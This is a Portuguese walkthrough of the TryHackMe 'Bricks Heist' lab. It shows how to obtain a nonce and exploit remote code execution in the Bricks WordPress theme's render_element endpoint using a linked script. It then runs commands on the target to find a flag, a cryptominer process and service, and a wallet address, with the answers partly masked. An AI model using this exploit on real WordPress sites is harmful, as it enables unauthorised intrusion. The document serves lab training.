# Bricks Heist

Sala: [TryHack3M: Bricks Heist](https://tryhackme.com/room/tryhack3mbricksheist)

## Preparação

Inicie a **Lab Machine** e anote o IP exibido. Use a Kali local conectada à VPN do TryHackMe. O site utiliza o nome `bricks.thm` e HTTPS. Configure `/etc/hosts` ou use `curl --resolve`, que associa o nome ao IP apenas nessa requisição:

```bash
export IP=<IP_DA_SALA>
curl -ks --resolve "bricks.thm:443:$IP" https://bricks.thm/ | head
```

Se a página mostrar o WordPress, examine o HTML até encontrar `bricksData`. O campo `nonce` desse objeto é necessário para a requisição à API do tema Bricks. Uma busca simples evita depender de um navegador:

```bash
curl -ks --resolve "bricks.thm:443:$IP" https://bricks.thm/ \
  | grep -o '"nonce":"[a-f0-9]*"' | head -1
```

## Executar um comando de prova

O endpoint `/wp-json/bricks/v1/render_element` aceita uma consulta manipulada que executa uma expressão PHP. O [script de consulta desta série](scripts/bricks_rce.py) extrai o nonce da página, constrói o corpo JSON da requisição e executa `id` no alvo. Ele não precisa abrir uma sessão interativa nem gravar arquivos no servidor.

```bash
python3 scripts/bricks_rce.py "$IP" id
```

A resposta deve incluir o usuário do servidor web. Troque `id` pelo comando necessário nas próximas etapas.

## Tarefa 1, pergunta 1 - What is the content of the hidden .txt file in the web folder?

O diretório web é revelado na própria saída do erro de PHP: `/data/www/default`. Liste arquivos de texto nesse diretório e leia aquele cujo nome parece um identificador hexadecimal:

```bash
python3 scripts/bricks_rce.py "$IP" "find /data/www/default -maxdepth 1 -type f -name '*.txt'"
python3 scripts/bricks_rce.py "$IP" 'cat /data/www/default/<ARQUIVO_HEXADECIMAL>.txt'
```

O conteúdo do arquivo hexadecimal retornado pelo segundo comando resolve a primeira pergunta.

Resposta: `THM{fl4...}`

## Tarefa 1, pergunta 2 - What is the name of the suspicious process?

Liste os processos e procure um executável dentro de `/lib/NetworkManager/` cujo nome não corresponda a uma função normal de rede:

```bash
python3 scripts/bricks_rce.py "$IP" 'ps -eo pid,user,comm,args'
```

O campo `comm` ou o nome do executável na linha suspeita é a segunda resposta.

Resposta: `nm-...`

## Tarefa 1, pergunta 3 - What is the service name affiliated with the suspicious process?

Liste as unidades em execução e procure aquela cujo `ExecStart` aponta para o processo da pergunta 2. Leia o nome da unidade, sem o sufixo `.service` se a sala não o solicitar:

```bash
python3 scripts/bricks_rce.py "$IP" 'systemctl list-units --type=service --state=running --no-pager'
python3 scripts/bricks_rce.py "$IP" 'systemctl cat <SERVICO>.service'
```

Resposta: `ubu...`

## Tarefa 1, pergunta 4 - What is the log file name of the miner instance?

No diretório do `ExecStart`, liste os arquivos e identifique o `.conf` que registra `Bitcoin Miner Thread Started` e uma linha `ID:`. Copie apenas o nome desse arquivo:

```bash
python3 scripts/bricks_rce.py "$IP" 'ls -lah /lib/NetworkManager'
python3 scripts/bricks_rce.py "$IP" 'head -n 15 /lib/NetworkManager/<ARQUIVO_DE_LOG>'
```

Resposta: `ine...`

## Tarefa 1, pergunta 5 - What is the wallet address of the miner instance?

Copie somente o valor hexadecimal após `ID:`. Faça três transformações: hexadecimal para bytes, Base64 para bytes e Base64 para texto. O resultado contém dois endereços `bc1` concatenados; separe-os e identifique qual deles possui transações no explorador de blocos.

```bash
python3 - <<'PY'
from base64 import b64decode
valor = '<ID_HEXADECIMAL_DO_LOG>'
texto = b64decode(b64decode(bytes.fromhex(valor))).decode()
print(texto)
PY
```

Separe os dois endereços `bc1` concatenados e consulte suas transações em um explorador Bitcoin. O endereço com transações é a resposta da quinta pergunta.

Resposta: `bc1...`

## Tarefa 1, pergunta 6 - The wallet address used has been involved in transactions between wallets belonging to which threat group?

Em uma transação do endereço da pergunta 5, compare os endereços de entrada com a [lista de endereços de moeda digital publicada pelo OFAC em 20/02/2024](https://ofac.treasury.gov/recent-actions/20240220). A página do OFAC identifica o grupo associado ao endereço relacionado.

Resposta: `Loc...`


## Arquivos auxiliares

- [bricks_rce.py](scripts/bricks_rce.py) - Reproduz a execução remota de comandos.
